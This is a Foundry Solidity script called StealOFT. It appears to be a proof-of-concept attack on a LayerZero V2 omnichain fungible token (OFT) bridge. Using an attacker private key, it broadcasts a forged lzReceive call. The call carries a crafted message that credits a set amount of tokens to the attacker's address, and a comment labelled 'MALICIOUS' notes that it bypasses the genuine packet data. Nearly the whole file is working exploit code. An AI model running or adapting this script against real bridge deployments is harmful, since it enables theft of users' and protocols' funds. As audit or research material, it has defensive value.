// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "forge-std/Script.sol";
import {
    ILayerZeroEndpointV2,
    Origin
} from "@layerzerolabs/lz-evm-protocol-v2/contracts/interfaces/ILayerZeroEndpointV2.sol";
import {UlnConfig} from "@layerzerolabs/lz-evm-messagelib-v2/contracts/uln/UlnBase.sol";
import {ExecutorConfig} from "@layerzerolabs/lz-evm-messagelib-v2/contracts/SendLibBase.sol";

interface IReceiveUln302 {
    function verify(bytes calldata _packetHeader, bytes32 _payloadHash, uint64 _confirmations) external;
    function commitVerification(bytes calldata _packetHeader, bytes32 _payloadHash) external;
}

contract StealOFT is Script {
    uint32 constant EXECUTOR_CONFIG_TYPE = 1;
    uint32 constant ULN_CONFIG_TYPE = 2;

    /// @notice Broadcasts transactions to set both Send ULN and Executor configurations for messages sent from Chain A to Chain B
    function run() external {
        address attacker = vm.envAddress("ATTACKER");
        address endpoint = vm.envAddress("ENDPOINT_ADDRESS");
        uint32 CHAIN2_EID = uint32(vm.envUint("CHAIN2_EID"));
        address OFT_ADDRESS_MAINNET = vm.envAddress("OFT_ADDRESS_MAINNET");
        bytes32 OFT_ADDRESS_ARBITRUM = bytes32(uint256(uint160(vm.envAddress("OFT_ADDRESS_ARBITRUM"))));

        uint64 nonce = 2;
        bytes32 _guid = bytes32(uint256(69)); // guid is a global unique identifier
        uint256 AMOUNT_TO_STEAL = 500e6;

        vm.startBroadcast(vm.envUint("PRIVATE_KEY_ATTACKER"));

        // struct memory Packet = {
        //     uint64 nonce; // the nonce of the message in the pathway
        //     uint32 srcEid; // the source endpoint ID
        //     address sender; // the sender address
        //     uint32 dstEid; // the destination endpoint ID
        //     bytes32 receiver; // the receiving address
        //     bytes32 guid; // a global unique identifier
        //     bytes message; // the message payload
        // }

        Origin memory _origin = Origin(
            CHAIN2_EID,
            OFT_ADDRESS_ARBITRUM, // only peers allowed, otherwise reverts
            nonce
        );

        bytes memory _message = abi.encodePacked(
            bytes32(uint256(uint160(attacker))), // address padded to 32 bytes
            uint64(AMOUNT_TO_STEAL) // amount in shared decimals
        );

        bytes memory _extraData = "";

        // If the state is Executable, your Executor should decode the packet's options
        // using the options.ts package and call the Endpoint's lzReceive function
        // with the packet information:
        // MALICIOUS: We dont use packet's data from event but our attack params, that we have verified and comitted
        ILayerZeroEndpointV2(endpoint).lzReceive(_origin, OFT_ADDRESS_MAINNET, _guid, _message, _extraData);

        vm.stopBroadcast();
    }
}
